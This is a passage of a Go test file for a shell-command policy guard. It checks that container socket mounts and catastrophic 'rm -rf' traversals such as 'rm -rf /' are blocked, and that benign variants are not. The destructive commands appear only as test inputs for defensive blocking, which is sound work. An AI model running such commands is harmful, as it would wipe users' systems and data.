				t.Fatalf("expected builtin:container:mount-sock match, got %+v", match)
			}
			if match.Decision != core.DecisionBlocked {
				t.Fatalf("decision = %s, want BLOCKED", match.Decision)
			}
		})
	}
}

func TestContainerMountSockDoesNotMatchDestinationOnlySocket(t *testing.T) {
	idx := BuildRuleIndex(BuiltinRules)
	tests := []string{
		"docker run -v /tmp:/var/run/docker.sock alpine",
		"podman run --volume=/tmp:/run/podman/podman.sock alpine",
	}
	for _, cmd := range tests {
		t.Run(cmd, func(t *testing.T) {
			match := EvaluateBuiltins(cmd, nil, nil, nil, idx)
			if match != nil && match.RuleID == "builtin:container:mount-sock" {
				t.Fatalf("destination-only socket path should not match mount-sock, got %+v", match)
			}
		})
	}
}

// --- EvaluateUserRules edge cases ---

func TestEvaluateUserRules_SkipsNilCompiledRule(t *testing.T) {
	cfg := &PolicyConfig{
		Rules: []PolicyRule{
			{Pattern: "test", Action: "caution", Reason: "test", compiled: nil},
		},
	}
	dec, _ := EvaluateUserRules("test command", cfg)
	if dec != "" {
		t.Errorf("expected empty decision for nil compiled rule, got %q", dec)
	}
}

// The hardcoded guard also protects callers that have not normalized argv
// paths through the core classifier (including fallback/error paths).
func TestHardcoded_RmCatastrophicTraversalWithoutNormalization(t *testing.T) {
	for _, cmd := range []string{
		"rm -r /tmp/../home",
		"rm -R /tmp/..",
		"rm -rf /tmp/foo/../../etc/",
		"rm -rf /",
	} {
		if decision, _ := EvaluateHardcoded(cmd); decision != core.DecisionBlocked {
			t.Errorf("%q: got %s, want BLOCKED", cmd, decision)
		}
	}
	for _, cmd := range []string{
		"rm -r /tmp/foo/../scratch",
		"rm -rf /home/user/../other",
		"rm -f /tmp/../home",
	} {
		if decision, _ := EvaluateHardcoded(cmd); decision == core.DecisionBlocked {
			t.Errorf("%q: unexpectedly blocked", cmd)
		}
	}
}
